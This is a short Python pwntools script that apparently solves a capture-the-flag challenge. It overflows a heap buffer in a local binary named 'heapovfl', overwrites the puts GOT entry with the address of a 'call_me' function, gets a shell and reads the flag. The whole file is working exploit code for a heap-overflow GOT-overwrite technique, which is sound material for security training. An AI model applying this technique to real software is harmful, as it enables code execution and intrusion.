from pwn import *
import re

elf = ELF('./heapovfl')

call_me = elf.symbols['call_me'] # execve
got = elf.got['puts'] # last plt in main

# overwrite pointer with GOT entry
payload = b"A" * 20
payload += p32(got)

# address to write into GOT
payload2 = p32(call_me)

io = process(['./heapovfl', payload, payload2])

#context.terminal = ['tmux', 'splitw', '-h']
#io = gdb.debug([elf.path, payload, payload2], '''b *main+297
#               c
#               x/wx 0x804a00c''')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
